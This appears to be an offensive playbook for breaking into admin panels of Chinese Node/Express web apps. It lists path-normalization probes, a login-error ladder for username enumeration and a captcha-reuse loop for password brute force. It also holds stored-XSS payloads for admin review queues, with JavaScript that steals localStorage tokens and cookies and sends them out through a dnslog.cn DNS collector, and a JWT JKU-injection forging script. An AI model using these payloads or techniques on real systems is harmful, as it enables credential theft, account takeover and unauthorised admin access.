# Admin gate matrices

## Path-normalization matrix

POST the protected route through each variant once; classify by response:

| Variant | Typical result | Meaning |
|---|---|---|
| `/api/account/list` | 401/403 `login expired` | auth middleware fired |
| `/api/ACCOUNT/LIST` | 403 same body | router case-insensitive, auth still applies |
| `/api/./account/list` | 403 same body | dot-segment normalized by server |
| `/api/%61ccount/list` | 404 `Cannot POST` | no decode-before-route |
| `/api/account//list` | 404 | strict router |
| `/api/account/list/` | 404 | no trailing-slash tolerance |
| `/api/account/list;.js` | 404 | no path-param tolerance |
| `/api/account/list..;/` | 404 | no Tomcat-style trick |
| `/api/account/list%20` | 404 | encoded space breaks match |
| `/api/account%2flist` | 404 | encoded slash breaks match |

403 = route exists, auth blocks. 404 = route not matched at all. Do not report case-variant 403 as a bypass.

## Admin login response ladder (CN Node/Express panels)

Probe order — each line is a distinct server-side check:

1. `{}` → `fields.user_name字段不能为空` (or equivalent) — field naming confirmed.
2. `user_name` only → password field error.
3. Both fields, no captcha → `图形验证码字段不能为空`.
4. Both + `captcha:"12345"`, no key → `图形验证码错误`.
5. Both + valid solved captcha + wrong password → `登陆密码不正确` / `密码错误` — **this response means the username exists**.
6. Valid captcha + correct password → `status:0` + token.

Unknown username typically returns the same wrong-password message; confirm user existence separately before interpreting.

## Captcha key lifecycle

- `POST /api/captcha` → `{key, captcha: data:image/png;base64,...}`.
- Key reusable across N failed logins; first *successful* captcha validation consumes it.
- Practical loop: fetch key → solve once with multi-threshold voting → try password candidates until the server stops answering "captcha wrong" → refetch only after consumption.

## Create-endpoint field probing

For a member-side create endpoint feeding an admin review queue:

1. `{}` → first required field name.
2. Add fields one at a time; expect `fields.<name>字段不能为空` until complete.
3. Enum values answer `字段值不合法` when the field is recognized but the value is out of range — bracket with 0/1/2/3/10/20.
4. A successful create returns the row id; use it with the info endpoint to confirm the stored content is raw (unescaped HTML survives).

## XSS payload set for admin review queues

Deliver through fields the admin opens in the panel: rich-text content, feedback body/images, KYC image URL fields.

Payloads (in likelihood order for React panels with a rich-text renderer):

```html
<img src=x onerror="EXFIL">
<svg onload="EXFIL">
<details open ontoggle="EXFIL">
<video><source onerror="EXFIL"></video>
<iframe srcdoc="<script>EXFIL</script>">
<a href="javascript:EXFIL">click</a>
```

`EXFIL` that survives CN networks and needs no CORS:

```js
var t=localStorage.getItem('token')||localStorage.getItem('<panel_token_key>')||
      JSON.stringify(localStorage)+'|'+document.cookie;
var b=btoa(unescape(encodeURIComponent(t))).replace(/[^a-zA-Z0-9]/g,'');
var i=0;(function f(){if(i*50<b.length){
  new Image().src='http://x'+i+'-'+b.slice(i*50,(i+1)*50)+'<dnslog-domain>';i++;setTimeout(f,400);
}})();
```

Get the collector: `curl -c cookie http://www.dnslog.cn/getdomain.php` → subdomain; poll `http://www.dnslog.cn/getrecords.php` with the same cookie. DNS beats webhook.site when the admin sits behind a CN network.

Also submit a `javascript:` URI in any image/link URL field — it executes on click in the panel origin if the field lands in an `href`.

## Token-forging probe

```python
hdr = {'alg':'RS256','typ':'JWT','kid':'k1','jku':'https://<writable-bucket>/jwks.json'}
# also try: embedded 'jwk', bare 'kid' with the bucket default
payloads = [{'user_id':'admin'},{'user_name':'admin'},{'id':1},{'sub':'admin'},{'uid':1},{'user_id':1}]
```

Write the matching public JWKS to the writable bucket first. All-401/403 across header × payload shapes closes JKU injection.
